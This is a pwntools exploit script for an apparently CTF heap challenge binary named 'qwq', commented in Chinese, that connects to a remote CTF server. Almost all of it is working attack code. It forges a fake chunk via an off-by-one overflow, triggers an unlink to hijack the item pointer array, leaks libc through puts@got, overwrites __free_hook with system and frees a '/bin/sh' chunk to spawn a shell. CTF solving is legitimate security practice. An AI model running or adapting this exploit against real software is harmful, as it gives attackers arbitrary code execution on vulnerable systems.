from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'

elf = ELF('./qwq')
p = remote('704562157973d4a8eb1d4b1e.tcp-ctf2.dasctf.com', 9999, ssl=True,
           sni='704562157973d4a8eb1d4b1e.tcp-ctf2.dasctf.com')

sla = lambda a, b: p.sendlineafter(a, b)
sa  = lambda a, b: p.sendafter(a, b)
uu64 = lambda b: u64(b.ljust(8, b'\x00'))

ITEMLIST = 0x6020C0          # struct itemlist[100]，16 字节/项：{int len; pad; char *name;}
GOT_PUTS = elf.got['puts']   # 0x602718


def add(size, content):
    sla(b'Your choice:', b'2')
    sla(b'Please enter the length of item name:', str(size).encode())
    sa(b'Please enter the name of item:', content)


def edit(idx, size, content):
    sla(b'Your choice:', b'3')
    sla(b'Please enter the index of item:', str(idx).encode())
    sla(b'Please enter the length of item name:', str(size).encode())
    sa(b'Please enter the new name of the item:', content)


def delete(idx):
    sla(b'Your choice:', b'4')
    sla(b'Please enter the index of item:', str(idx).encode())


def show():
    sla(b'Your choice:', b'1')


# ---- 1. 布局：chunk0 = 0x90（usable 0x88），chunk1 = 0x100（size=0x101），chunk2 垫底 ----
add(0x88, b'A' * 8)
add(0xf8, b'B' * 8)
add(0x88, b'A')

# ---- 2. 溢出：伪造假块（放在 chunk0 用户区起点）+ 改 chunk1 的 prev_size/size ----
# 假块头必须合法：size 在 smallbin 范围，否则 unlink 走 largebin 分支读 fd_nextsize → SIGSEGV
payload  = p64(0) + p64(0x81)
payload += p64(0x6020B0) + p64(0x6020B8)   # 假块 fd / bk = A-0x18 / A-0x10
payload += b'A' * 0x60
payload += p64(0x80)                       # chunk1.prev_size = chunk0.size - 0x10
edit(0, 0x88, payload)                     # 长度正好 0x88，程序补的 \0 把 chunk1.size 0x101 → 0x100

# ---- 3. free(chunk1) → unlink(chunk0) → itemlist[0].name = 0x6020B0 ----
delete(1)

# ---- 4. 改指针数组：item[1].name = &puts@got（offset 0x18 必须保持 0x6020B0！）----
payload  = b'A' * 0x18
payload += p64(0x6020B0)                   # item[0].name 保持（change_item 读完会 reload 它）
payload += p64(0)                          # item[1].len
payload += p64(GOT_PUTS)                   # item[1].name = &puts@got
payload += p64(0)                          # item[2].len
payload += p64(0x6020B0)                   # item[2].name 保持，后续继续用
edit(0, 0x40, payload)

# ---- 5. 泄露 libc（远程 libc = 2.23 / Ubuntu 16.04）----
show()
raw = p.recvuntil(b'2 :', timeout=3)
i = raw.find(b'1 : ')
puts_addr = uu64(raw[i + 4:i + 10])
libc_base = puts_addr - 0x6f690
system = libc_base + 0x45390
free_hook = libc_base + 0x3c67a8
log.success('puts = %#x  libc_base = %#x  system = %#x' % (puts_addr, libc_base, system))

# ---- 6. item[1].name = &__free_hook ----
payload  = b'A' * 0x18
payload += p64(0x6020B0)
payload += p64(0)
payload += p64(free_hook)
payload += p64(0)
payload += p64(0x6020B0)
edit(0, 0x40, payload)

# ---- 7. __free_hook = system ----
edit(1, 8, p64(system))

# ---- 8. free("/bin/sh") → system("/bin/sh") ----
add(0x10, b'/bin/sh\x00')      # 下标 3（0/1/2 都非空）
delete(3)

p.interactive()

# ── 小抄：中文提示必须 .encode() ──────────────────────────────
# b'请选择操作：'         ❌ SyntaxError：bytes 字面量只允许 ASCII
# '请选择操作：'.encode()  ✅ 先 str 再编码成 bytes（默认 utf-8）
